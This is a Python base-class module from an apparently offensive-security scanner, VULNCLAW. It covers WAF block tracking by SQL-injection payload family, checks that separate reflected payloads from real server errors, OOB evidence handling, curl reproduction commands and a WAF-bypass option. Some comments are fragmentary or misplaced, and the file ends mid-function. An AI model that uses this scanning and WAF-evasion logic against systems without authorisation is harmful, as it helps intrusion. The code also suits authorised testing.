# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/base.py
"""
漏洞检测引擎基类 - 修复版 v4.8
修复：增加 enable_waf_bypass 全局开关控制
"""
import asyncio
import time
import random
import os
import re
import difflib
from abc import ABC, abstractmethod
from urllib.parse import urlparse, parse_qs
from collections import UserDict
from typing import Dict, List, Optional, Tuple

from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get, obfuscate_payload, ensure_scheme, is_timeout_result,
)
from vulnclaw.core.detectors.spa_detector import SpaFingerprintDetector
from vulnclaw.core.reflective_validator import ReflectiveValidator


# P1-15b: Effective duration (seconds) for WAF bypass failure memory——retry allowed after timeout (target/policy may have changed)
_WAF_BYPASS_FAILED_TTL = 900.0
_DIFFLIB_MAX_CHARS = 20000
_NORMALIZE_MAX_CHARS = 100_000

# Incident: testaspnet.vulnweb.com/ReadNews.aspx?id=1 is a confirmed injection point
_WAF_BODY_SIG_MIN_LEN = 4
_WAF_BODY_TOKEN_MIN_LEN = 40
_WAF_BODY_TOKEN_SCAN_CAP = 200
_B64_CHARS = frozenset("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=_-.")


# Incident: hard_lab's /waf_sqli blocks only " or " but bail judgment is **parameter-level**
_WAF_FAMILY_BAIL = 2
_WAF_ABANDON_FAMILIES = 2
_WAF_PROTECTED_FAMILIES = ('time',)  # Time-based blind injection is an independent detection aspect; do not give up parameters without trying.
_WAF_GLOBAL_BAIL = 4


def classify_payload_family(payload):
    """把 payload 归入检测族（纯函数，无 IO，可单测）。

    族 = 一组会被同一类 WAF 规则拦下的 payload。族划分必须与 WAF 规则粒度同量级，
    否则"按族放弃"依然会丢族。返回 or / and / time / union / quote / other。
    """
    up = str(payload or '').upper()
    flat = up.replace(' ', '')
    if any(k in up for k in ('SLEEP(', 'PG_SLEEP(', 'WAITFOR', 'DBMS_LOCK', 'BENCHMARK(')):
        return 'time'
    if 'UNION' in up:
        return 'union'
    if ' OR ' in up or "'OR" in flat or flat.startswith('OR'):
        return 'or'
    if ' AND ' in up or "'AND" in flat or flat.startswith('AND'):
        return 'and'
    if "'" in up or '"' in up:
        return 'quote'
    return 'other'


class WafBlockTracker:
    """WAF 族级拦截跟踪器（每次参数检测独立实例，避免跨轮/跨调用污染计数）。

    事故背景见 `_WAF_FAMILY_BAIL` 上方注释：参数级 bail 让"只拦 OR 族"的 WAF
    顺手丢掉 AND/时间族全部 payload ⇒ 真洞漏报。本类把判定下沉到族维度：

    * 同族被拦达到 `family_bail` ⇒ 该族放弃（后续同族 payload 不再发请求）；
    * 被放弃的族数达到 `abandon_families` ⇒ 放弃整个参数（泛规则 WAF）；
    * 受保护族（默认 time）尚未尝试过时 ⇒ 暂不放弃整个参数（时间盲注是独立检测面，
      其它族被拦不能替代它）。
    """

    def __init__(self, family_bail=_WAF_FAMILY_BAIL, abandon_families=_WAF_ABANDON_FAMILIES,
                 protected_families=_WAF_PROTECTED_FAMILIES, global_bail=_WAF_GLOBAL_BAIL):
        self._family_bail = max(1, int(family_bail or 1))
        self._abandon_families = max(1, int(abandon_families or 1))
        self._protected = tuple(protected_families or ())
        self._global_bail = max(1, int(global_bail or 1))
        self._counts = {}
        self._exhausted = set()
        self._total = 0

    @property
    def total(self):
        """本参数累计被 WAF 阻断次数（族维度合计）。"""
        return self._total

    @property
    def exhausted_families(self):
        """已被放弃的族（排序后返回，便于日志）。"""
        return sorted(self._exhausted)

    def exhausted(self, family):
        """该族是否已被放弃（放弃后不再为其发请求）。"""
        return family in self._exhausted

    def untried_families(self, remaining):
        """remaining 中**从未被拦过**的族 —— 即一次请求都还没发出去的检测面。

        只要还剩一个，就不能因封顶放弃整个参数：那些族没有观测依据，
        "这个参数没有 SQLi" 这句话就还没有证据基础。
        """
        fam_set = set(remaining or ())
        return sorted(f for f in fam_set if self._counts.get(f, 0) == 0)

    def note_block(self, family, remaining=()):
        """记一次族级阻断，返回后续动作：continue / skip_family / abandon_param。

        `remaining` 传本参数还没跑到的 payload 族，用于判断封顶是否真该放弃参数。
        """
        self._total += 1
        self._counts[family] = self._counts.get(family, 0) + 1
        # There were 4 times with no findings. The intention of the cap is not to block all target packets indefinitely, but the definition of "blocking" must be
        # There are no untried ones left in the remaining set — otherwise, the cap would become a random false positive generator.
        _untried = self.untried_families(remaining)
        if self._total >= self._global_bail and not _untried:
            self._exhausted.add(family)
            return 'abandon_param'
        if self._counts[family] < self._family_bail:
            return 'continue'
        self._exhausted.add(family)
        if len(self._exhausted) >= self._abandon_families and not _untried:
            return 'abandon_param'
        return 'skip_family'

    def protected_pending(self, families):
        """受保护族（如时间盲注）是否还没被尝试过。"""
        if self._total >= self._global_bail and not self.untried_families(families):
            return False
        fam_set = set(families or ())
        for _f in self._protected:
            if _f in fam_set and self._counts.get(_f, 0) == 0:
                return True
        return False


def _inside_long_token(text: str, start: int, end: int) -> bool:
    """命中区间 `[start,end)` 是否被包在长度 >= _WAF_BODY_TOKEN_MIN_LEN 的长 token 内。

    base64/长随机串里出现任意两三字母组合是必然事件，不是 WAF 措辞。
    """
    left = start
    steps = 0
    while left > 0 and text[left - 1] in _B64_CHARS and steps < _WAF_BODY_TOKEN_SCAN_CAP:
        left -= 1
        steps += 1
    right = end
    steps = 0
    n = len(text)
    while right < n and text[right] in _B64_CHARS and steps < _WAF_BODY_TOKEN_SCAN_CAP:
        right += 1
        steps += 1
    return (right - left) >= _WAF_BODY_TOKEN_MIN_LEN


def _body_signature_hits(resp_lower: str, sig: str) -> bool:
    """正文侧的 WAF 签名匹配，带两道约束（2026-11-08 漏报事故后新增）。

    约束 1 · 长度 < _WAF_BODY_SIG_MIN_LEN 的签名**只允许在响应头命中**。
             `F5` / `X-Pan` 这类两三字符串在任意正文里都可能偶然出现；响应头是
             边缘设备自己注入的强证据，正文不是。限在强证据面 ⇒ 既保留 F5 检出
             （头里有 X-Cnection / X-F5-Client-IP / BigIP / F5），又不误判。
    约束 2 · 命中若落在长 base64/字母数字 token 内部，忽略该次命中并继续向后找。
    """
    sig_l = str(sig or "").lower()
    if not sig_l or len(sig_l) < _WAF_BODY_SIG_MIN_LEN:
        return False
    start = 0
    while True:
        idx = resp_lower.find(sig_l, start)
        if idx < 0:
            return False
        if not _inside_long_token(resp_lower, idx, idx + len(sig_l)):
            return True
        start = idx + 1


# In core/utils.py, the _http_request method must handle failure, deduplication, circuit breaking, budget, and guard interception uniformly.
_TRANSPORT_SENTINEL_PREFIXES = (
    "[REQUEST-",            # [REQUEST-FAILED] / [REQUEST-DEDUPLICATED] / [REQUEST-BREAKER] /
                            # [REQUEST-BUDGET] / [REQUEST-KILLSWITCH] …
    "Blocked by egress/",
)


def is_transport_sentinel(status, text) -> bool:
    """判定 `(status, text)` 是否是**框架控制面自述文本**（压根没拿到服务端字节）。

    True = 本次响应没有服务端输出可用：传输层失败（status<=0 / 非整数），
    或正文是去重/熔断/预算/急停哨兵串、egress 护栏降级串
    （见 _TRANSPORT_SENTINEL_PREFIXES）。这类文本**绝不可**当漏洞证据，
    也不可参与任何 diff 比对——它与真实响应天然长度/词集合悬殊。
    与 is_server_output 的差别：这里**不要求正文非空**（空正文同样不可比对）。
    """
    try:
        if status is None:
            return True
        if int(status) <= 0:
            return True
    except (TypeError, ValueError):
        return True
    body = str(text or "").lstrip()
    for prefix in _TRANSPORT_SENTINEL_PREFIXES:
        if body.startswith(prefix):
            return True
    return False


# (Tested on 2026-10-20 [R9]): The retry strategy must be **tiered**, not to retreat and retry for sentinels uniformly.
# Most of the total time (602s) is spent, and the 2nd to 4th attempts are bound to fail as well (budget/circuit breaking/emergency stop/deduplication are all **control surface
# decisions, and retries will not change the conclusion). Only **instant transmission failure** is worth retrying.
_RETRYABLE_SENTINEL_PREFIXES = (
    "[REQUEST-FAILED]",     # Connection reset/timeout/DNS fluctuation — instant, worth retrying
    "Blocked by egress/",   # Guard determination depends on runtime status, and retries may allow passage
)


def is_retryable_transport_failure(status, text) -> bool:
    """判定一次**传输层失败**是否值得退避重试（与 is_transport_sentinel 配套）。

    只在 is_transport_sentinel(...) 为 True 时有意义。判据：
      1. status > 0（拿到了服务端字节）⇒ False，不该走到这里；
      2. 命中 _RETRYABLE_SENTINEL_PREFIXES ⇒ True（瞬时故障）；
      3. 命中其它 "[REQUEST-" 前缀（DEDUPLICATED / BREAKER / BUDGET / KILLSWITCH）
         ⇒ False —— 控制面决策，重试必然同样失败；
      4. 其余（status<=0 但正文空/非哨兵）⇒ True，保守重试。
    """
    try:
        if int(status) > 0:
            return False
    except (TypeError, ValueError):
        pass
    body = str(text or "").lstrip()
    for prefix in _RETRYABLE_SENTINEL_PREFIXES:
        if body.startswith(prefix):
            return True
    for prefix in _TRANSPORT_SENTINEL_PREFIXES:
        if body.startswith(prefix):
            return False
    return True


def is_server_output(status, text) -> bool:
    """判定 `(status, text)` 是否为**服务端真实响应**（可作为漏洞证据的来源）。

    判据（纵深防御的第一层，只认"服务端自己吐出来的字节"）：
      1. status 必须是可解析的正整数（传输层失败一律是 0）；
      2. 正文非空；
      3. 正文不是传输层哨兵 / 护栏降级串（见 _TRANSPORT_SENTINEL_PREFIXES）。

    返回 False **不代表**目标不可打——只代表本次没有可用的服务端输出证据，
    引擎应跳过该 payload 或转走 OOB / 时间盲注等其它证据通道。
    """
    if is_transport_sentinel(status, text):
        return False
    return bool(str(text or "").lstrip())


# (On 2026-11-08 [70 reports of evidence accidents]): **Reflection ≠ Error**. (e.g., "Invalid property class.module..."), it must be recognized.
#
#
_REFLECT_WINDOW_CHARS = 400


def _payload_fragments(payload: str, min_len: int = 6) -> List[str]:
    """把 payload 拆成可用于反射识别的片段（按分隔符切，保留够长的）。"""
    raw = str(payload or "")
    if not raw:
        return []
    parts = re.split(r"[&=;\s'\"<>()\[\]{},|]+", raw)
    out: List[str] = []
    for part in parts:
        piece = part.strip()
        if len(piece) >= min_len and piece not in out:
            out.append(piece)
    if len(raw) >= min_len and raw not in out:
        out.insert(0, raw)
    return out


def _payload_variants(payload: str) -> List[str]:
    """payload 在响应里可能出现的几种字面形态（原文 / percent-encoded / quote_plus）。

    事故背景：目标把 query 原样拼进 <form action> 时通常是**编码后**文本，
    只拿原文比对会漏判回声（2026-11-08 修 prototype_pollution 时实测）。
    """
    from urllib.parse import quote, quote_plus
    out: List[str] = []
    for v in (str(payload or ""), quote(str(payload or ""), safe=""), quote_plus(str(payload or ""))):
        if len(v) >= 6 and v not in out:
            out.append(v)
    return out


def is_likely_reflection(body: str, payload: str) -> bool:
    """响应体是否只是把 **payload 原文反射回来**（而不是服务端解析后的报错）。

    判据：payload 全串命中 ⇒ 反射（True）。
          否则若 >= 2 个长度 >= 6 的 payload 片段命中 ⇒ 反射（True）。
    用途：任何"响应里出现某特征词"型判据，在匹配前先过这一关；
    反射文本绝不能当服务端解析证据（见 is_server_output 的同类事故）。
    """
    text = str(body or "")
    if not text:
        return False
    raw = str(payload or "")
    for variant in _payload_variants(raw):
        if variant in text:
            return True
    hits = 0
    for frag in _payload_fragments(raw):
        if frag != raw and frag in text:
            hits += 1
            if hits >= 2:
                return True
    return False


def find_signature_outside_payload(body: str, signatures, payload: str) -> str:
    """返回首个「不是回声」的签名命中，无则返回空串。

    两层排除（2026-11-08 事故驱动）：
      1. 签名本身是 payload 的组成部分（class.module / __proto__ 这类）⇒ 只要目标
         反射 query 就一定命中，这是回声不是解析证据，直接跳过；
      2. 签名在响应里的那一次出现落在 payload 反射区间内 ⇒ 同样是回声，换下一次
         出现继续找（避免「页面模板自带该词」与「反射回来」混为一谈）。
    """
    text = str(body or "")
    if not text:
        return ""
    text_l = text.lower()
    payload_l = str(payload or "").lower()
    spans: List[Tuple[int, int]] = []
    for variant in (v.lower() for v in _payload_variants(payload_l)):
        _start = 0
        while True:
            _idx = text_l.find(variant, _start)
            if _idx < 0:
                break
            spans.append((_idx, _idx + len(variant)))
            _start = _idx + 1
    for sig in (signatures or []):
        sig_l = str(sig or "").lower()
        if not sig_l:
            continue
        # ⇒ The fallback pool **must** exclude requires_artifact engines; their calls can only be enqueued by explicit producers.
        if sig_l in payload_l and not spans:
            continue
        pos = text_l.find(sig_l)
        while pos >= 0 and any(a <= pos and pos + len(sig_l) <= b for a, b in spans):
            pos = text_l.find(sig_l, pos + 1)
        if pos >= 0:
            return str(sig)
    return ""

def build_curl_command(url: str, method: str = "GET", data=None, headers: Optional[Dict] = None) -> str:
    """P2-5: 生成可执行的 curl 复现命令（供各引擎 findings 使用）。"""
    from urllib.parse import urlencode
    url = ensure_scheme(url, "https")
    parts = ["curl", "-s", "-i", "-X", method]
    for k, v in (headers or {}).items():
        parts.append(f"-H '{k}: {v}'")
    if data is not None:
        if isinstance(data, dict):
            data = urlencode(data)
        parts.append(f"--data '{data}'")
    parts.append(f"'{url}'")
    return " ".join(parts)


def enrich_finding(
    finding: Dict,
    method: str = "GET",
    headers: Optional[Dict] = None,
    normal_resp: Optional[tuple] = None,
    attack_resp: Optional[tuple] = None,
) -> Dict:
    """P2-5: 为 finding 补充 reproduction_steps 与 curl_command（报告 PoC 复现）。"""
    f = dict(finding)
    curl_cmd = f.get("curl_command") or build_curl_command(
        f.get("url", ""), method=method, headers=headers
    )
    f["curl_command"] = curl_cmd
    if not f.get("reproduction_steps"):
        steps = [f"1. 发送请求：{curl_cmd}"]
        param = f.get("parameter", "")
        if param:
            steps.append(f"2. 在参数 {param} 注入恶意载荷，观察响应是否符合漏洞特征（见上方证据）。")
        steps.append("3. 对比正常/恶意请求的响应差异，确认漏洞可复现。")
        f["reproduction_steps"] = "\n".join(steps)
    if attack_resp is not None and len(attack_resp) >= 2 and attack_resp[1]:
        _a_status, _a_text = attack_resp[0], str(attack_resp[1] or "")
        if _a_text.strip():
            try:
                from vulnclaw.ai.orchestration.evidence_pack import _smart_truncate

                f["response_preview"] = _smart_truncate(
                    _a_text, budget=2000, markers=("syntax", "root:", "uid=", "<script", "{{", "127.0.0.1")
                )
            except Exception:  # noqa: BLE001 - Packager not ready does not affect old paths
                f["response_preview"] = _a_text[:2000]
            if normal_resp is not None and len(normal_resp) >= 2:
                _b_status = normal_resp[0]
                _b_len = max(1, len(str(normal_resp[1] or "")))
                _a_len = len(_a_text)
                f["diff_ratio"] = round(abs(_a_len - _b_len) / _b_len, 4)
                f["status_shift"] = bool(
                    (_a_status >= 500 and _b_status < 500) or (_a_status != _b_status)
                )
            payload = str(f.get("payload", "") or "").strip()
            if len(payload) >= 4:
                f["echo_feature"] = (
                    payload.lower() in _a_text.lower()
                )
    return attach_oob_evidence(f)


def _channel_is_http(channel: str) -> bool:
    """通道串 "provider:protocol"（B 侧 evidence_view）或裸 protocol 均判断 HTTP。"""
    return str(channel or "").rsplit(":", 1)[-1].strip().lower() == "http"


def _query_oob_via_module(finding: Dict) -> Optional[Dict]:
    """SP15.1 合流适配：OOB 证据查询的双接口统一入口。

    优先级：
      1) B 侧实供 get_oob_evidence(token) -> List[evidence_view]
         （evidence_view 固定四键 oob_ts/oob_channel/oob_token/oob_detail，取首条映射平铺）
      2) 早期约定 query_oob_evidence(token) -> {ts, channel, token, detail}
    模块未就绪 / 异常 / 无命中一律返回 None——调用方优雅跳过、不写字段（低误报铁律）。
    """
    try:
        from vulnclaw.core import oob_channel as _oc
    except Exception:  # noqa: BLE001 - B-side module not ready
        return None
    token = finding.get("oob_token") or finding.get("url") or ""
    getter = getattr(_oc, "get_oob_evidence", None)
    if callable(getter):
        try:
            views = getter(token) or []
        except Exception:  # noqa: BLE001
            views = []
        view = views[0] if views else None
        if isinstance(view, dict):
            return {
                "ts": str(view.get("oob_ts", "") or ""),
                "channel": str(view.get("oob_channel", "") or ""),
                "token": str(view.get("oob_token", "") or ""),
                "detail": str(view.get("oob_detail", "") or ""),
            }
    query = getattr(_oc, "query_oob_evidence", None)
    if callable(query):
        try:
            legacy = query(token)
        except Exception:  # noqa: BLE001
            legacy = None
        if isinstance(legacy, dict):
            return legacy
    return None

def attach_oob_evidence(finding: Dict) -> Dict:
    """SP14.3 (A线): 尽力附加 OOB 回调证据段（有则写、无则跳过）。

    数据源优先级：finding 自带 oob 上下文（引擎在验证阶段已填）-> 尝试
    try-import vulnclaw.core.oob_channel 的 query_oob_evidence 查询接口
    （B 侧提供，未就绪时优雅跳过，不抛错、不写字段、互不阻塞）。
    写出平行字段 finding["oob_evidence"] = {ts/channel/token/detail/curl}，
    不改变现有 str evidence 的兼容性；JSON 报告自动随 dict 序列化，
    HTML/Markdown/SARIF 由报告侧按字段渲染。
    """
    f = dict(finding)
    oob = f.get("oob") or f.get("oob_evidence")
    if not isinstance(oob, dict):
        oob = _query_oob_via_module(f)
    if not isinstance(oob, dict):
        return f
    ts = str(oob.get("ts", "") or "")
    token = str(oob.get("token", "") or "")
    channel = str(oob.get("channel", "dns") or "dns")
    detail = str(oob.get("detail", "") or "")
    curl = ""
    if _channel_is_http(channel) and detail:
        curl_url = detail.split()[-1] if " " in detail else detail
        if curl_url.startswith("http"):
            curl = f"curl -s '{curl_url}'"
    if not ts and not token and not detail:
        return f
    f["oob_evidence"] = {
        "ts": ts,
        "channel": channel,
        "token": token,
        "detail": detail,
        "curl": curl,
    }
    return f


_CHAIN_STATUS_KEYS = ("status", "http_status", "status_code", "http_code")

_RESPONSE_FRAGMENT_RE = re.compile(
    r"context\s*=\s*[A-Za-z_-]+|<pre\b|<script\b|</script>|<\?php|\{\{.*?\}\}", re.I
)

_ECHO_VERIFIED_FLAGS = (
    "ab_verified",
    "reflection_verified",
    "time_based",
    "digit_skeleton_verified",
    "lfi_verified",
)

_ECHO_KEYWORD_RE = re.compile(r"反射|回显|reflect|echo|状态码|差异", re.I)


def _chain_http_status(finding: Dict) -> Optional[int]:
    """多键取 HTTP 状态码：按 `_CHAIN_STATUS_KEYS` 顺序取首个**非空**值。

    与旧实现 `f.get("status") or f.get("http_status")` 语义一致（`0` 是有效状态，
    不能被 `or` 链吞成 None），只是把键面扩到 `status_code` / `http_code`。
    """
    f = finding if isinstance(finding, dict) else {}
    for key in _CHAIN_STATUS_KEYS:
        value = f.get(key)
        if value is None or value == "":
            continue
        return value
    return None


def _evidence_echo_signal(finding: Dict) -> bool:
    """正向判定 finding 是否**真的**带回了回显/差分证据（纯函数，只读入参）。

    三支判据，任一成立即为 True：

      1. 结构化技术字段（引擎自证，最可信）：`diff_ratio` 为数值且 != 0、
         `ab_verified` / `reflection_verified` / `time_based` /
         `digit_skeleton_verified` / `lfi_verified` 为 True、`sql_error_phrases` 非空；
      2. evidence 里出现响应片段形态（`context=body` / `<pre>` / `<script>` …）——
         引擎把服务端字节贴进证据，本身就是回显凭据；
      3. evidence 含旧的文本关键词（反射/回显/reflect/echo/状态码/差异）——
         向后兼容分支，不得删除。

    只有「什么技术凭据都没有、evidence 又是普通叙述」时才返回 False：下游
    `phases_verify._downgrade_unconfirmed_verdict` 依赖 False 来降级，因此本函数
    **不许**退化成恒 True。
    """
    f = finding if isinstance(finding, dict) else {}
    evidence = str(f.get("evidence", "") or "")
    if _ECHO_KEYWORD_RE.search(evidence):
        return True
    if _RESPONSE_FRAGMENT_RE.search(evidence):
        return True
    ratio = f.get("diff_ratio")
    if ratio is not None and not isinstance(ratio, bool):
        try:
            if float(ratio) != 0.0:
                return True
        except (TypeError, ValueError):
            pass
    for flag in _ECHO_VERIFIED_FLAGS:
        if f.get(flag) is True:
            return True
    phrases = f.get("sql_error_phrases")
    if isinstance(phrases, str):
        if phrases.strip():
            return True
    elif isinstance(phrases, (list, tuple, set, frozenset)) and len(phrases) > 0:
        return True
    return False


def annotate_chain_info(finding: Dict, url: str, param: str) -> Dict:
    """S2.1: 为 finding 附加结构化链信息（HTTP 状态/可控点/回显特征/可链性）。

    跨引擎攻击链路由（S2.2 chain_router）消费此字段：
      - SSRF -> 内网探测 / Redis 未授权
      - 文件上传 / LFI -> 可执行文件 -> RCE 链
    统一在 V100 orchestrator 的引擎结果后处理阶段调用，各引擎无需各自实现。
    `echo_feature` 由 `_evidence_echo_signal` 正向判定（结构化技术凭据优先，旧的
    文本关键词分支保留）；`http_status` 由 `_chain_http_status` 多键取值。
    """
    f = dict(finding or {})
    ftype = str(f.get("type", "")).lower()
    status = _chain_http_status(f)
    chainable = any(
        k in ftype
        for k in ("ssrf", "ssr", "upload", "上传", "lfi", "文件包含", "cmdi", "rce", "命令执行")
    )
    echo_feature = _evidence_echo_signal(f)
    f["echo_feature"] = bool(echo_feature)
    ratio = f.get("diff_ratio")
    if ratio is not None and not isinstance(ratio, bool):
        try:
            f["has_response_diff"] = float(ratio) != 0.0
        except (TypeError, ValueError):
            f["has_response_diff"] = False
    else:
        f["has_response_diff"] = bool(echo_feature)
    f["chain_info"] = {
        "http_status": status,
        "controllable_point": "param" if param else "unknown",
        "echo_feature": echo_feature,
        "chainable": chainable,
        "finding_type": f.get("type", ""),
        "version": 1,
    }
    return f


class CaseInsensitiveDict(UserDict):
    def __getitem__(self, key):
        return self.data.get(key.lower())

    def __setitem__(self, key, value):
        self.data[key.lower()] = value

    def __delitem__(self, key):
        del self.data[key.lower()]

    def get(self, key, default=None):
        return self.data.get(key.lower(), default)

    def __contains__(self, key):
        return key.lower() in self.data

    @classmethod
    def from_dict(cls, d: Dict) -> "CaseInsensitiveDict":
        instance = cls()
        for k, v in d.items():
            instance[k] = v
        return instance


class BaseEngine(ABC):
    name: str = "base"
    description: str = "基础漏洞检测引擎"
    payloads: List[Tuple[str, str]] = []
    priority_params: List[str] = []

    max_payloads: int = 20
    enable_obfuscation: bool = True
    ab_verify_threshold: float = 0.25
    time_based_threshold: float = 4.5

    #
    # Conversely: engines set to True **must** have producers, otherwise they are "ready but unable to run".
    # Tasks (not hard-coded engine names, new sample engines require no changes);
    #           （`src/vulnclaw/config/settings.py`，alias `ARTIFACT_PATHS`）；
    #           `{"type": "artifact_scan", "engine": …, "artifact": …, "target": …}`
    # The coupling "requires_artifact=True ⇒ must be in _known_unscheduled" must be nailed down
    #        ② tests/test_re_static_guard.py::test_sample_engines_are_declared_unscheduled_not_silently_dropped
    # (True name see above line) — the "comment reference to non-existent guard" itself is a false guarantee.
    # "Response length changed abnormally 100%", wrap **transport layer failure** as "suspicious injection".
    requires_artifact: bool = False

    NORMAL_RESP_CACHE_TTL: int = 60

    def __init__(self, spa_detector: Optional[SpaFingerprintDetector] = None):
        self._waf_bypass_cache: Dict[str, List[str]] = {}
        self._payload_cache: Dict[str, List[Tuple[str, str]]] = {}
        self._cache_max_size = settings.engine_cache_max_size
        self._ai_generator = None
        self._enable_smart_waf = os.getenv("ENABLE_SMART_WAF_BYPASS", "false").lower() == "true"
        self._waf_bypass_tool = None
        self._normal_resp_cache: Dict[str, Tuple[Tuple[int, str, Dict], float]] = {}
        self._normal_resp_lock = asyncio.Lock()
        self.spa_detector = spa_detector
        self.reflective_validator = ReflectiveValidator()

    def _normalize_response(self, text: str) -> str:
        if not text:
            return ""
        if len(text) > _NORMALIZE_MAX_CHARS:
            return text
        text = re.sub(r'["\']csrf_token["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{16,}["\']', '', text)
        text = re.sub(r'["\']_token["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{16,}["\']', '', text)
        text = re.sub(r'["\']authenticity_token["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{16,}["\']', '', text)
        text = re.sub(r'["\']nonce["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{8,}["\']', '', text)
        text = re.sub(r'["\']state["\']?\s*[:=]\s*["\'][a-zA-Z0-9]{8,}["\']', '', text)
        text = re.sub(r'\btimestamp["\']?\s*[:=]\s*\d{10,}', '', text)
        text = re.sub(r'\btime["\']?\s*[:=]\s*\d{10,}', '', text)
        text = re.sub(r'\bts["\']?\s*[:=]\s*\d{10,}', '', text)
        text = re.sub(r'"timestamp":\s*\d{13,}', '', text)
        text = re.sub(r'"ts":\s*\d{13,}', '', text)
        text = re.sub(r'"time":\s*\d{13,}', '', text)
        text = re.sub(r'"created_at":\s*\d{13,}', '', text)
        text = re.sub(r'"updated_at":\s*\d{13,}', '', text)
        text = re.sub(r'"expires_at":\s*\d{13,}', '', text)
        text = re.sub(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}', '', text, flags=re.I)
        text = re.sub(r'\b[a-f0-9]{32,64}\b', '', text, flags=re.I)
        if ".css?v=" in text or ".js?v=" in text:
            text = re.sub(r'[a-zA-Z0-9-_]{1,200}\.(css|js)\?v=[a-zA-Z0-9]+', '', text)
        if ".css?ver=" in text or ".js?ver=" in text:
            text = re.sub(r'[a-zA-Z0-9-_]{1,200}\.(css|js)\?ver=[a-zA-Z0-9]+', '', text)
        text = re.sub(r'\b_=\d{10,}', '', text)
        text = re.sub(r'\bnonce=\d{10,}', '', text)
        text = re.sub(r'\brandom=\d{10,}', '', text)
        return text

    def is_server_output(self, status, text) -> bool:
        """本次 `(status, text)` 是否为服务端真实输出（可作漏洞证据来源）。

        2026-10-18：注入类引擎的 evidence **必须**来自本次请求的响应体，
        且该响应体必须是服务端真实吐出的字节——仅凭"请求发出去了 / 目标可连 /
        返回 200"不得判定注入成立。传输层失败、去重、熔断、预算与护栏拦截
        都返回 status=0 + 哨兵串，那些串里含 127.0.0.1 / localhost 等 token，
        历史上被直接当成"响应内容"写进了 finding 的 evidence（反射型自证误报）。
        委托到模块级 is_server_output，各引擎统一口径。
        """
        return is_server_output(status, text)

    def strip_payload_reflection(self, text: str, *payloads: str) -> str:
        """移除响应中被回显的 payload 本身（原文/URL编码形态）。

        准确率修复：回显型目标（如 httpbin /get）会把注入参数原样回显到响应里，
        导致 A/B 两个响应"天然不同"（回显的 payload 文本不同），布尔盲注 A/B 验证
        由此产生大量误报。对比前先把各自响应中的 payload 剥掉，只比较剩余差异。
        """
        if not text:
            return text or ""
        cleaned = text
        for p in payloads:
            if not p:
                continue
            try:
                from html import escape as _html_escape
                from urllib.parse import quote, unquote

                forms = [
                    quote(quote(p, safe=""), safe=""),
                    _html_escape(p, quote=True),
                    _html_escape(p, quote=False),
                    quote(p, safe=""),
                    unquote(p),
                    p,
                ]
                seen_forms = set()
                for form in forms:
                    if not form or form in seen_forms:
                        continue
                    seen_forms.add(form)
                    cleaned = cleaned.replace(form, "")
            except Exception:  # noqa: BLE001
                logger.debug("suppressed exception (engine audit)")
        return cleaned

    def has_response_diff(
        self,
        normal_resp: Tuple[int, str, Dict],
        attack_resp: Tuple[int, str, Dict],
        threshold: float = None
    ) -> Tuple[bool, float]:
        if threshold is None:
            threshold = self.ab_verify_threshold

        if hasattr(self, 'spa_detector') and self.spa_detector and self.spa_detector.get_spa_status():
            threshold = max(0.1, threshold * 0.3)

        normal_status, normal_text = normal_resp[0], normal_resp[1]
        attack_status, attack_text = attack_resp[0], attack_resp[1]

        # (Historically, it was fed a whole round of bad baselines with "request failure spoofing (200, '', {})").
        if is_transport_sentinel(normal_status, normal_text):
            return False, 0.0
        if is_transport_sentinel(attack_status, attack_text):
            return False, 0.0

        # Background: the check-only fallback once turned 5xx error pages into (0,"",{})
        if not str(normal_text or "").strip():
            return False, 0.0

        if len(normal_text) == 0 and len(attack_text) == 0 and normal_status == attack_status:
            return False, 0.0

        # leading to SSI/EL and similar
        # After allowing error page content, the diff side must also tighten simultaneously, otherwise "500 error page vs 200 attack response"
        # Calculates a huge length_diff ⇒ Returns to those "suspected" false positives from history (same incident as comment on L596 of this file).
        if normal_status != 200 and attack_status != normal_status:
            return False, 0.0

        if normal_status == 200 and len(normal_text) == 0:
            if len(attack_text) == 0:
                return False, 0.0
            if len(attack_text) > 0 and attack_status == 200:
                return False, 0.0

        normal_clean = self._normalize_response(normal_text)
        attack_clean = self._normalize_response(attack_text)
        # Remove dynamic values that commonly vary between otherwise identical responses.
        dynamic_value_patterns = [
            r'(?i)(?:timestamp|created[_-]?at|updated[_-]?at|expires[_-]?at|nonce|token|csrf[_-]?token|session[_-]?id|request[_-]?id|trace[_-]?id|random|cache[_-]?bust)\s*["\']?\s*[:=]\s*["\']?[A-Za-z0-9._-]{6,}["\']?',
            r'(?i)(?:[?&](?:_|\w*(?:token|nonce|timestamp|random|cachebust))=)[A-Za-z0-9._%+-]{6,}',
        ]
        for pattern in dynamic_value_patterns:
            normal_clean = re.sub(pattern, '', normal_clean)
            attack_clean = re.sub(pattern, '', attack_clean)

        normal_len = max(1, len(normal_clean))
        attack_len = len(attack_clean)

        length_diff = abs(attack_len - normal_len) / normal_len

        content_diff = 0.0
        if normal_len > 50 and attack_len > 50:
            normal_words = set(normal_clean.split())
            attack_words = set(attack_clean.split())
            if normal_words and attack_words:
                intersection = normal_words & attack_words
                union = normal_words | attack_words
                if union:
                    content_diff = 1 - len(intersection) / len(union)
        elif normal_len > 0 or attack_len > 0:
            if (normal_len == 0) != (attack_len == 0):
                content_diff = 0.8
            else:
                # Use character-level difflib similarity; otherwise, "1 row: id=1" vs "2 rows returned"
                # Such short differences may be incorrectly judged as unchanged → Boolean/error-based injection false positives.
                if (len(normal_clean) > _DIFFLIB_MAX_CHARS
                        or len(attack_clean) > _DIFFLIB_MAX_CHARS):
                    _nw = set(normal_clean.split())
                    _aw = set(attack_clean.split())
                    _union = _nw | _aw
                    content_diff = (
                        1 - len(_nw & _aw) / len(_union) if _union else 0.0
                    )
                else:
                    ratio = difflib.SequenceMatcher(
                        None, normal_clean, attack_clean).ratio()
                    content_diff = 1.0 - ratio

